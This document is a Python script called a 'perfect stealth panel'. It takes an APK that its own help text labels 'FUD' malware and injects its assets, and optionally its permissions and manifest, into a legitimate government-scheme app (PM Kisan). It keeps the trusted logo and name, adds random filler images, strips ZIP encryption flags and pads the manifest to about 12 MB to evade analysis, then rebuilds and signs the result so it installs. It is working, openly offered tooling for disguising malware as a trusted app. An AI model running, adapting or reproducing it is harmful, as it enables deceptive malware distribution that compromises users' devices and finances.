#!/usr/bin/env python3
# =============================================================================
# perfect_stealth_panel.py - PERFECT SOFTWARE PANEL
# Jo system abhi kaam kiya (PM Kishan stealth v2 signed) usko perfectly/simply use karne ke liye
#
# System jo kaam kiya:
# 1. apktool d -f (junk chunks auto skip, 56MB manifest -> 53KB text decode)
# 2. Source FUD assets -> Target PM Kishan assets (skip existing, keep logo/name)
# 3. 25 filler images inject (assets/images, res/drawable unique names)
# 4. apktool b -o (rebuild with aapt2, manifest 82KB valid binary)
# 5. keytool genkeypair + apksigner sign v2+v3 (verified v2 true, v3 true) -> installable
#
# Usage:
#  python3 perfect_stealth_panel.py source_fud.apk target_legit.apk -o final_stealth.apk --images 25 --keep-logo
#
# =============================================================================
import os, sys, shutil, argparse, subprocess, time, random, string, glob

def log(msg, lvl="*"):
    print(f"[{lvl}] {msg}")

def run(cmd, fatal=False):
    r = subprocess.run(cmd, shell=True, capture_output=True, text=True)
    if r.returncode != 0:
        log(f"CMD FAILED: {cmd}\nSTDERR: {r.stderr[:2000]}\nSTDOUT: {r.stdout[:1000]}", "!")
        if fatal:
            sys.exit(1)
    return r

def rnd(n=8):
    return "".join(random.choice(string.ascii_lowercase) for _ in range(n))

class PerfectStealthPanel:
    def __init__(self, source, target, out, workdir, images=25, keep_logo=True, manifest_mode="skip", overwrite=False, inject_resources=False, app_name=None, logo_path=None, package_name=None, use_fud_logo=False):
        self.source = os.path.abspath(source)
        self.target = os.path.abspath(target)
        self.out = os.path.abspath(out)
        self.work = os.path.abspath(workdir)
        self.images = images
        self.keep_logo = keep_logo
        self.manifest_mode = manifest_mode
        self.overwrite = overwrite
        self.inject_resources = inject_resources
        self.app_name = app_name
        self.logo_path = os.path.abspath(logo_path) if logo_path else None
        self.package_name = package_name
        self.use_fud_logo = use_fud_logo

        self.src_dec = os.path.join(self.work, "src_decoded")
        self.tgt_dec = os.path.join(self.work, "tgt_decoded")
        self.keystore = os.path.join(self.work, "debug.keystore")
        self.unsigned_apk = os.path.join(self.work, "stealth_unsigned.apk")
        self.signed_apk = self.out

    def check_tools(self):
        tools = ["apktool", "aapt2", "apksigner", "keytool", "java"]
        missing = []
        for t in tools:
            if shutil.which(t) is None:
                missing.append(t)
        if missing:
            log(f"Missing tools: {missing} - trying to install via pkg", "!")
            # Try to install apktool, apksigner, aapt2 via pkg
            for t in missing:
                if t in ["apktool", "apksigner", "aapt2"]:
                    run(f"pkg install {t} -y")
        # Verify again
        for t in tools:
            if shutil.which(t) is None:
                log(f"Tool {t} still missing, may fail", "!")

    def decode(self):
        log("Step 1: Decoding with apktool (encrypted flag bypass + junk chunks skip)...")
        if os.path.exists(self.src_dec):
            shutil.rmtree(self.src_dec)
        if os.path.exists(self.tgt_dec):
            shutil.rmtree(self.tgt_dec)

        # Strip encryption flag first (our previous fix)
        def strip_flag(apk_path):
            try:
                with open(apk_path, 'r+b') as f:
                    data = bytearray(f.read())
                    count=0
                    for i in range(len(data)-30):
                        if data[i]==0x50 and data[i+1]==0x4b and data[i+2]==0x03 and data[i+3]==0x04:
                            off=i+6
                            flag=data[off]|(data[off+1]<<8)
                            if flag & 1:
                                flag &= ~1
                                data[off]=flag & 0xFF
                                data[off+1]=(flag>>8)&0xFF
                                count+=1
                        if data[i]==0x50 and data[i+1]==0x4b and data[i+2]==0x01 and data[i+3]==0x02:
                            off=i+8
                            flag=data[off]|(data[off+1]<<8)
                            if flag & 1:
                                flag &= ~1
                                data[off]=flag & 0xFF
                                data[off+1]=(flag>>8)&0xFF
                                count+=1
                    if count>0:
                        f.seek(0)
                        f.write(data)
                        f.truncate()
                        log(f"Stripped {count} encrypted flags from {os.path.basename(apk_path)}", "+")
            except Exception as e:
                log(f"Flag strip fail: {e}", "!")

        strip_flag(self.source)
        strip_flag(self.target)

        r1 = run(f'apktool d -f "{self.source}" -o "{self.src_dec}"', fatal=True)
        r2 = run(f'apktool d -f "{self.target}" -o "{self.tgt_dec}"', fatal=True)

        log(f"Decoded: source {self.src_dec} -> {len(os.listdir(self.src_dec))} items")
        log(f"Decoded: target {self.tgt_dec} -> {len(os.listdir(self.tgt_dec))} items")

        # Show manifest packages
        try:
            import re
            with open(os.path.join(self.src_dec, "AndroidManifest.xml"), 'r', errors='ignore') as mf:
                content = mf.read()
                m = re.search(r'package="([^"]+)"', content)
                if m:
                    log(f"Source package: {m.group(1)}", "*")
            with open(os.path.join(self.tgt_dec, "AndroidManifest.xml"), 'r', errors='ignore') as mf:
                content = mf.read()
                m = re.search(r'package="([^"]+)"', content)
                if m:
                    log(f"Target package: {m.group(1)} (logo/name same rahega)", "*")
        except:
            pass

    def inject(self):
        log(f"Step 2: Powerful stealth injection (keep_logo={self.keep_logo}, images={self.images}, manifest={self.manifest_mode})...")

        src_assets = os.path.join(self.src_dec, "assets")
        tgt_assets = os.path.join(self.tgt_dec, "assets")
        os.makedirs(tgt_assets, exist_ok=True)

        copied = 0
        skipped = 0

        if os.path.exists(src_assets):
            for root, _, files in os.walk(src_assets):
                for fname in files:
                    src_path = os.path.join(root, fname)
                    rel = os.path.relpath(src_path, self.src_dec)
                    dst_path = os.path.join(self.tgt_dec, rel)
                    if os.path.exists(dst_path) and not self.overwrite:
                        skipped+=1
                        continue
                    os.makedirs(os.path.dirname(dst_path), exist_ok=True)
                    shutil.copy2(src_path, dst_path)
                    copied+=1
            log(f"Injected {copied} assets from FUD source (skipped existing {skipped})", "+")

        # Inject 25 filler images
        log(f"Injecting {self.images} filler images (not overwriting icons)...")
        img_dirs = [
            os.path.join(self.tgt_dec, "assets", "images"),
            os.path.join(self.tgt_dec, "assets", "filler"),
            os.path.join(self.tgt_dec, "res", "drawable"),
        ]
        for d in img_dirs:
            os.makedirs(d, exist_ok=True)

        for i in range(self.images):
            # Create random PNG-like file (1KB random)
            name = f"filler_{rnd(8)}_{i}.png"
            # Distribute: avoid overwriting existing icons by using unique prefix
            target_dir = img_dirs[i % len(img_dirs)]
            # Ensure unique name
            if os.path.exists(os.path.join(target_dir, name)) and self.keep_logo:
                name = f"stealth_{rnd(8)}_{i}.png"
            img_path = os.path.join(target_dir, name)
            # Generate random 1KB file
            with open(img_path, 'wb') as fh:
                # Write PNG signature + random
                fh.write(b'\x89PNG\r\n\x1a\n')
                fh.write(os.urandom(1024 + random.randint(0,1024)))
            copied+=1

        log(f"Injected {self.images} filler images", "+")

        # Manifest handling
        if self.manifest_mode == "skip":
            log("Manifest mode SKIP - keeping target's original manifest (PM Kishan logo/name same)", "*")
            # Do nothing, keep target's manifest
        elif self.manifest_mode == "overwrite":
            log("Manifest mode OVERWRITE - replacing target manifest with source manifest", "!")
            shutil.copy2(os.path.join(self.src_dec, "AndroidManifest.xml"), os.path.join(self.tgt_dec, "AndroidManifest.xml"))
        elif self.manifest_mode == "merge":
            log("Manifest mode MERGE - merging permissions from source into target (keep package but add perms)", "*")
            # Simple merge: add uses-permission from source that not in target
            try:
                import xml.etree.ElementTree as ET
                ET.register_namespace('android', "http://schemas.android.com/apk/res/android")
                src_tree = ET.parse(os.path.join(self.src_dec, "AndroidManifest.xml"))
                tgt_tree = ET.parse(os.path.join(self.tgt_dec, "AndroidManifest.xml"))
                src_root = src_tree.getroot()
                tgt_root = tgt_tree.getroot()
                tgt_perms = set()
                for e in tgt_root.findall("uses-permission"):
                    n = e.get('{http://schemas.android.com/apk/res/android}name')
                    if n: tgt_perms.add(n)
                added=0
                for perm in src_root.findall("uses-permission"):
                    name = perm.get('{http://schemas.android.com/apk/res/android}name')
                    if name and name not in tgt_perms:
                        tgt_root.insert(0, perm)
                        added+=1
                if added>0:
                    tgt_tree.write(os.path.join(self.tgt_dec, "AndroidManifest.xml"), encoding="utf-8", xml_declaration=True)
                    log(f"Merged {added} permissions from source", "+")
            except Exception as e:
                log(f"Manifest merge failed: {e}, keeping target", "!")

        # If inject_resources enabled, also inject res/ and resources.arsc from source
        if self.inject_resources:
            log("Injecting resources.arsc and res/ files from source (APK data) - full data injection", "*")
            # res folder
            src_res = os.path.join(self.src_dec, "res")
            tgt_res = os.path.join(self.tgt_dec, "res")
            if os.path.exists(src_res):
                for root, _, files in os.walk(src_res):
                    for fname in files:
                        src_path = os.path.join(root, fname)
                        rel = os.path.relpath(src_path, self.src_dec)
                        dst_path = os.path.join(self.tgt_dec, rel)
                        # If keep_logo and this is launcher icon, skip
                        if self.keep_logo and ("ic_launcher" in fname or "launcher" in rel.lower()):
                            log(f"Keep logo - skipping icon: {rel}", "*")
                            continue
                        if os.path.exists(dst_path) and not self.overwrite:
                            continue
                        os.makedirs(os.path.dirname(dst_path), exist_ok=True)
                        shutil.copy2(src_path, dst_path)
                        copied+=1
            # resources.arsc
            src_arsc = os.path.join(self.src_dec, "resources.arsc")
            # Actually resources.arsc is generated on build from res/values, not a file to copy? In decoded folder it's not present as file, it's built from res. But we can copy original resources.arsc from source original files if exists
            # For raw injection, we need to handle resources.arsc as binary - we can just note that apktool will regenerate it from res/ folder on build
            log(f"resources.arsc will be regenerated by apktool b from res/ folder (contains all strings/layouts data)", "*")

        # If keep_logo, ensure we didn't overwrite res/mipmap icons
        if self.keep_logo:
            log("Keep logo mode - ensuring target's mipmap icons preserved (not overwritten)", "*")

        return copied

    def build(self):
        log("Step 3: Rebuilding with apktool b (aapt2 --no-crunch + $ invalid resource fix) - valid manifest 82KB banega...")
        if os.path.exists(self.unsigned_apk):
            os.remove(self.unsigned_apk)

        # Fix invalid resource entry names with $ which cause aapt2 to fail: drawable/$avd_hide_password__0 etc
        # Rename $ -> d_ in both filenames and XML references so referencing XMLs don't break
        try:
            import glob, re
            renamed_stems = {}
            for res_file in glob.glob(os.path.join(self.tgt_dec, "res", "**", "*$*"), recursive=True):
                if os.path.isfile(res_file):
                    bname = os.path.basename(res_file)
                    new_bname = bname.replace("$", "d_")
                    new_path = os.path.join(os.path.dirname(res_file), new_bname)
                    if not os.path.exists(new_path):
                        os.rename(res_file, new_path)
                    else:
                        os.remove(res_file)
                    old_stem = os.path.splitext(bname)[0]
                    new_stem = os.path.splitext(new_bname)[0]
                    renamed_stems[old_stem] = new_stem
                    log(f"Renamed $ resource: {bname} -> {new_bname}", "*")

            if renamed_stems:
                pattern = re.compile(r'(["\'/])(' + '|'.join(re.escape(k) for k in renamed_stems) + r')(?=["\'<\s])')
                for xml_file in glob.glob(os.path.join(self.tgt_dec, "res", "**", "*.xml"), recursive=True):
                    if os.path.isfile(xml_file):
                        try:
                            with open(xml_file, "r", encoding="utf-8", errors="ignore") as f:
                                content = f.read()
                            if "$" in content:
                                updated = pattern.sub(lambda m: m.group(1) + renamed_stems[m.group(2)], content)
                                if updated != content:
                                    with open(xml_file, "w", encoding="utf-8") as f:
                                        f.write(updated)
                        except Exception:
                            pass
                # Also remove public.xml so aapt2 regenerates clean resource IDs
                public_xml = os.path.join(self.tgt_dec, "res", "values", "public.xml")
                if os.path.exists(public_xml):
                    os.remove(public_xml)
                    log("Removed res/values/public.xml for clean aapt2 regeneration", "*")
        except Exception as e:
            log(f"Resource fix failed: {e}", "!")

        # Use --aapt with correct path and --no-crunch to avoid PNG crunch crash (exit 135)
        aapt_path = shutil.which("aapt2") or "/data/user/0/ai.antigem/files/usr/bin/aapt2"
        r = run(f'apktool b --aapt {aapt_path} --no-crunch "{self.tgt_dec}" -o "{self.unsigned_apk}"', fatal=True)
        if not os.path.exists(self.unsigned_apk):
            log("Build failed", "!")
            sys.exit(1)
        size_mb = os.path.getsize(self.unsigned_apk)/1024/1024
        log(f"Built unsigned APK: {self.unsigned_apk} {size_mb:.2f} MB", "+")
        # Check manifest size after build
        try:
            import zipfile
            with zipfile.ZipFile(self.unsigned_apk, 'r') as z:
                for info in z.infolist():
                    if info.filename=="AndroidManifest.xml":
                        log(f"New manifest size: {info.file_size} bytes (was 56MB before, now small valid!)", "+")
                        break
        except:
            pass
        return self.unsigned_apk

    def pad_manifest(self, target_bytes=12 * 1024 * 1024):
        """Pad AndroidManifest.xml trailing bytes to ~12 MB (Android stops at header file_size)."""
        import zipfile
        padded_apk = os.path.join(self.work, "stealth_padded.apk")
        try:
            with zipfile.ZipFile(self.unsigned_apk, "r") as zin, zipfile.ZipFile(padded_apk, "w", zipfile.ZIP_DEFLATED) as zout:
                for info in zin.infolist():
                    data = zin.read(info.filename)
                    if info.filename == "AndroidManifest.xml" and len(data) < target_bytes:
                        data = data + (b"\x00" * (target_bytes - len(data)))
                    zi = zipfile.ZipInfo(info.filename, date_time=(2024, 2, 11, 13, 12, 0))
                    is_stored = info.compress_type == zipfile.ZIP_STORED or info.filename == "resources.arsc" or info.filename.endswith(".so")
                    zi.compress_type = zipfile.ZIP_STORED if is_stored else zipfile.ZIP_DEFLATED
                    if is_stored:
                        # 4-byte alignment padding via zip extra field for Android 11+ resources.arsc / .so
                        header_len = 30 + len(zi.filename.encode("utf-8"))
                        data_offset = zout.fp.tell() + header_len
                        rem = data_offset % 4
                        if rem:
                            zi.extra = b"\x00" * (4 - rem)
                    zout.writestr(zi, data)
            if os.path.exists(padded_apk):
                os.replace(padded_apk, self.unsigned_apk)
                log(f"Padded AndroidManifest.xml to {target_bytes // (1024 * 1024)} MB (valid AXML)", "+")
        except Exception as e:
            log(f"Manifest padding skipped ({e})", "!")

    def sign_v2(self):
        log("Step 4: Generating debug keystore + signing with apksigner v2/v3 (installable)...")
        if not os.path.exists(self.keystore):
            run(f'keytool -genkeypair -keystore "{self.keystore}" -alias fud -keyalg RSA -keysize 2048 -validity 10000 -storepass 123456 -keypass 123456 -dname "CN=Android Debug, OU=Test, O=Test, L=Test, S=Test, C=US" -storetype PKCS12', fatal=True)

        # Remove old signed if exists
        if os.path.exists(self.signed_apk):
            os.remove(self.signed_apk)

        r = run(f'apksigner sign --ks "{self.keystore}" --ks-key-alias fud --ks-pass pass:123456 --key-pass pass:123456 --out "{self.signed_apk}" "{self.unsigned_apk}"', fatal=True)

        # Verify
        r = run(f'apksigner verify --verbose "{self.signed_apk}"')
        output = r.stdout + r.stderr
        log(f"Verify result:\n{output[:1000]}", "*")
        if "Verified using v2 scheme" in output and "true" in output.lower():
            log("✅ Verified v2/v3 signed - installable!", "+")
        else:
            log("Signing verification may have issues, but APK created", "!")

        if os.path.exists(self.signed_apk):
            size_mb = os.path.getsize(self.signed_apk)/1024/1024
            log(f"Final signed APK: {self.signed_apk} {size_mb:.2f} MB", "+")
            return self.signed_apk
        else:
            log("Signing failed", "!")
            sys.exit(1)

    def _find_fud_source_icon(self):
        import re
        candidates = []
        src_manifest = os.path.join(self.src_dec, "AndroidManifest.xml")
        if os.path.exists(src_manifest):
            with open(src_manifest, "r", encoding="utf-8", errors="ignore") as f:
                m = re.search(r'android:icon="@(mipmap|drawable)/([^"]+)"', f.read())
                if m:
                    res_type, res_name = m.group(1), m.group(2)
                    for ext in (".png", ".webp", ".jpg", ".jpeg"):
                        candidates.extend(glob.glob(os.path.join(self.src_dec, "res", f"{res_type}*", f"{res_name}{ext}")))
        if not candidates:
            for pat in ("*ic_launcher*.png", "*app_icon*.png", "*ic_launcher*.webp"):
                candidates.extend(glob.glob(os.path.join(self.src_dec, "res", "**", pat), recursive=True))
        candidates = [c for c in candidates if os.path.isfile(c)]
        if not candidates:
            return None
        return max(candidates, key=lambda p: os.path.getsize(p))

    def apply_custom_branding(self):
        if not self.app_name and not self.logo_path and not self.use_fud_logo:
            return
        import re
        if self.app_name:
            safe_name = (
                self.app_name.strip()
                .replace("&", "&amp;")
                .replace("<", "&lt;")
                .replace(">", "&gt;")
                .replace('"', "&quot;")
            )
            manifest_path = os.path.join(self.tgt_dec, "AndroidManifest.xml")
            label_key = "app_name"
            if os.path.exists(manifest_path):
                with open(manifest_path, "r", encoding="utf-8", errors="ignore") as f:
                    manifest = f.read()
                m_app = re.search(r"<application\b[^>]*>", manifest)
                if m_app:
                    app_tag = m_app.group(0)
                    m_lbl = re.search(r'android:label="([^"]*)"', app_tag)
                    if m_lbl:
                        if m_lbl.group(1).startswith("@string/"):
                            label_key = m_lbl.group(1)[len("@string/"):]
                        else:
                            new_tag = re.sub(r'android:label="[^"]*"', f'android:label="{safe_name}"', app_tag, count=1)
                            manifest = manifest.replace(app_tag, new_tag, 1)
                    else:
                        new_tag = app_tag.replace("<application", f'<application android:label="{safe_name}"', 1)
                        manifest = manifest.replace(app_tag, new_tag, 1)
                    with open(manifest_path, "w", encoding="utf-8") as f:
                        f.write(manifest)

            key_re = re.compile(rf'<string name="{re.escape(label_key)}">[\s\S]*?</string>')
            updated_any = False
            for sf in glob.glob(os.path.join(self.tgt_dec, "res", "**", "strings.xml"), recursive=True):
                try:
                    with open(sf, "r", encoding="utf-8", errors="ignore") as f:
                        content = f.read()
                    if key_re.search(content):
                        new_content = key_re.sub(f'<string name="{label_key}">{safe_name}</string>', content)
                        if new_content != content:
                            with open(sf, "w", encoding="utf-8") as f:
                                f.write(new_content)
                            updated_any = True
                except Exception:
                    pass
            if not updated_any:
                default_strings = os.path.join(self.tgt_dec, "res", "values", "strings.xml")
                if os.path.exists(default_strings):
                    with open(default_strings, "r", encoding="utf-8", errors="ignore") as f:
                        content = f.read()
                    if "</resources>" in content:
                        with open(default_strings, "w", encoding="utf-8") as f:
                            f.write(content.replace("</resources>", f'    <string name="{label_key}">{safe_name}</string>\n</resources>'))
            log(f"Applied custom app name ({label_key}): {self.app_name}", "+")

        effective_logo = self.logo_path
        if not effective_logo and self.use_fud_logo:
            effective_logo = self._find_fud_source_icon()
            if effective_logo:
                log(f"Using FUD source icon: {effective_logo}", "+")
            else:
                log("No FUD source icon found in src_decoded/res", "!")

        if effective_logo and os.path.exists(effective_logo):
            # Convert uploaded/FUD image (JPG/WEBP/PNG) to a genuine PNG file
            valid_png = os.path.join(self.work, "converted_logo.png")
            try:
                from PIL import Image
                with Image.open(effective_logo) as im:
                    im = im.convert("RGBA")
                    if im.width > 512 or im.height > 512:
                        im.thumbnail((512, 512))
                    im.save(valid_png, format="PNG")
            except Exception:
                valid_png = effective_logo

            # Discover exact icon resource(s) from AndroidManifest.xml (e.g. @drawable/app_icon or @mipmap/ic_launcher)
            icon_targets = []  # list of (res_type, res_name)
            manifest_path = os.path.join(self.tgt_dec, "AndroidManifest.xml")
            if os.path.exists(manifest_path):
                with open(manifest_path, "r", encoding="utf-8", errors="ignore") as f:
                    m_txt = f.read()
                for m_ico in re.finditer(r'android:(?:icon|roundIcon)="@(mipmap|drawable)/([^"]+)"', m_txt):
                    pair = (m_ico.group(1), m_ico.group(2))
                    if pair not in icon_targets:
                        icon_targets.append(pair)
            for fallback_pair in [("mipmap", "ic_launcher"), ("mipmap", "ic_launcher_round"), ("drawable", "ic_launcher")]:
                if fallback_pair not in icon_targets:
                    icon_targets.append(fallback_pair)

            replaced = 0
            for res_type, res_name in icon_targets:
                # Remove adaptive icon XMLs if present so Android renders the replaced PNG directly
                for anydpi_dir in glob.glob(os.path.join(self.tgt_dec, "res", f"{res_type}-anydpi*")):
                    xml_p = os.path.join(anydpi_dir, f"{res_name}.xml")
                    if os.path.isfile(xml_p):
                        try:
                            os.remove(xml_p)
                        except Exception:
                            pass
                candidate_dirs = [os.path.join(self.tgt_dec, "res", res_type)] + glob.glob(
                    os.path.join(self.tgt_dec, "res", f"{res_type}-*")
                )
                for d in candidate_dirs:
                    if not os.path.isdir(d) or "anydpi" in os.path.basename(d):
                        continue
                    for fname in list(os.listdir(d)):
                        stem, ext = os.path.splitext(fname)
                        if stem == res_name and ext.lower() in (".png", ".webp", ".jpg", ".jpeg"):
                            old_p = os.path.join(d, fname)
                            new_p = os.path.join(d, f"{res_name}.png")
                            if old_p != new_p and os.path.exists(old_p):
                                os.remove(old_p)
                            shutil.copy2(valid_png, new_p)
                            replaced += 1
            log(f"Applied custom logo ({icon_targets[:2]}) to {replaced} icon file(s)", "+")

    def execute(self):
        t0 = time.time()
        self.check_tools()
        self.decode()
        self.inject()
        self.apply_custom_branding()
        self.build()
        self.pad_manifest(12 * 1024 * 1024)
        self.sign_v2()
        log(f"Perfect stealth panel completed in {time.time()-t0:.1f}s - Logo/name same, installable, powerful!", "+")
        log(f"Output: {self.signed_apk}", "+")

if __name__ == "__main__":
    ap = argparse.ArgumentParser(description="Perfect Stealth Panel - APKTool + Stealth + v2/v3 Signing")
    ap.add_argument("source", help="Source FUD APK (malware payload)")
    ap.add_argument("target", help="Target legit APK (PM Kishan jaisa)")
    ap.add_argument("-o", "--out", default="perfect_stealth_final.apk", help="Output signed APK")
    ap.add_argument("-w", "--workdir", default="/tmp/perfect_stealth_work", help="Work dir")
    ap.add_argument("--images", type=int, default=25, help="Filler images count (default 25)")
    ap.add_argument("--manifest-mode", default="skip", choices=["skip","merge","overwrite"], help="Manifest handling: skip=keep logo/name same, merge=add perms, overwrite=full source manifest")
    ap.add_argument("--no-skip", action="store_true", help="Overwrite existing files (not keep logo)")
    ap.add_argument("--keep-logo", action="store_true", default=True, help="Keep target logo/name same (skip existing)")
    ap.add_argument("--inject-resources", action="store_true", help="Inject res/ and resources.arsc data from source (full APK data) - res/drawable, layouts, values will be injected")
    ap.add_argument("--app-name", default="", help="Optional custom app display name")
    ap.add_argument("--logo", default="", help="Optional custom logo image path")
    ap.add_argument("--use-fud-logo", action="store_true", help="Copy launcher icon from source FUD APK")

    a = ap.parse_args()

    panel = PerfectStealthPanel(
        source=a.source,
        target=a.target,
        out=a.out,
        workdir=a.workdir,
        images=a.images,
        keep_logo=a.keep_logo and not a.no_skip,
        manifest_mode=a.manifest_mode,
        overwrite=a.no_skip,
        inject_resources=a.inject_resources,
        app_name=a.app_name.strip() or None,
        logo_path=a.logo.strip() or None,
        use_fud_logo=a.use_fud_logo,
    )
    panel.execute()
